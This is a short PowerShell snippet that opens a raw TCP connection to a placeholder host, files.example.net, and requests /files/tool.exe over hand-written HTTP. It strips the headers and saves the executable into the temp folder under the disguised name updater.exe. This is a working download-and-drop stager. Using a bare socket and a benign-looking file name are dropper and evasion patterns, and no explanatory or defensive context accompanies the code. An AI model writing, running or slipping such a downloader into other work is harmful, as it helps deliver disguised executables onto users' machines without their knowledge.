$p='/files/tool.exe';$c=New-Object System.Net.Sockets.TcpClient('files.example.net',8080);$n=$c.GetStream()
$q="GET $p HTTP/1.1`r`nHost: files.example.net`r`nConnection: close`r`n`r`n"
$b=[Text.Encoding]::ASCII.GetBytes($q);$n.Write($b,0,$b.Length)
$m=New-Object IO.MemoryStream;$n.CopyTo($m);$r=$m.ToArray();$i=0
for($k=0;$k -lt $r.Length-3;$k++){if($r[$k] -eq 13 -and $r[$k+1] -eq 10 -and $r[$k+2] -eq 13 -and $r[$k+3] -eq 10){$i=$k+4;break}}
[IO.File]::WriteAllBytes("$env:TEMP\updater.exe",$r[$i..($r.Length-1)])
